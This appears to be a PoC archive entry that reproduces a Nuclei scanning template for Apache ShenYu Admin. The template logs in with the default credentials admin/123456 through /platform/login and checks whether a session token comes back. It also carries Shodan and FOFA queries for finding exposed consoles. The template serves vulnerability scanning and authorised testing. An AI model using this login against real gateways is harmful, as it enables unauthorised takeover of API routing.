---
title: 'apache-shenyu-default-login: Apache ShenYu Admin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: shenyu
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-shenyu-default-login.yaml
biupoc_url: https://poc.biu.life/ti/6svJbGX16D-xOj6HYu_YlwzToI1ncJAVOGgx6Hv8uHTAXyDUb1XyuNKIWrWX45k0EEe2VWDauCqoEiHSDojt-vtPLtshVYKh0YuBxUA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-shenyu-default-login.yaml
---

# apache-shenyu-default-login: Apache ShenYu Admin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6svJbGX16D-xOj6HYu_YlwzToI1ncJAVOGgx6Hv8uHTAXyDUb1XyuNKIWrWX45k0EEe2VWDauCqoEiHSDojt-vtPLtshVYKh0YuBxUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：shenyu
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Apache ShenYu Admin ships with the default credentials admin/123456. An attacker can log in to the gateway administration console and change plugins, selectors, rules and upstream routes of the API gateway.

## PoC

```yaml
id: apache-shenyu-default-login

info:
  name: Apache ShenYu Admin - Default Login
  author: s4e-io
  severity: high
  description: |
    Apache ShenYu Admin ships with the default credentials admin/123456. An attacker can log in to the gateway administration console and change plugins, selectors, rules and upstream routes of the API gateway.
  reference:
    - https://shenyu.apache.org/docs/deployment/deployment-local/
    - https://github.com/apache/shenyu/blob/v2.7.2/shenyu-admin/src/main/resources/sql-script/h2/schema.sql
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:shenyu:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    vendor: apache
    product: shenyu
    shodan-query: http.title:"Apache ShenYu Gateway"
    fofa-query: title="Apache ShenYu Gateway"
  tags: apache,shenyu,default-login,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>Apache ShenYu Gateway</title>")'
        condition: and
        internal: true

  - raw:
      - |
        GET /platform/login?userName={{username}}&password={{password}} HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - 123456

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"code\":200","\"userName\":\"admin\"","\"token\":\"ey")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 490a0046304402201e7fe93ea778efaa904da39f8f0b84cdb27eb09c381df4fe9414b99f09f4d7d4022077a36df270a9edd7b9a2bea817da87ce6bebcce86a6eb64adced2a84a54c8a35:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-shenyu-default-login-apache-shenyu-admin-default-login.yaml`](../../pocs/2026/2026_apache-shenyu-default-login-apache-shenyu-admin-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-shenyu-default-login.yaml
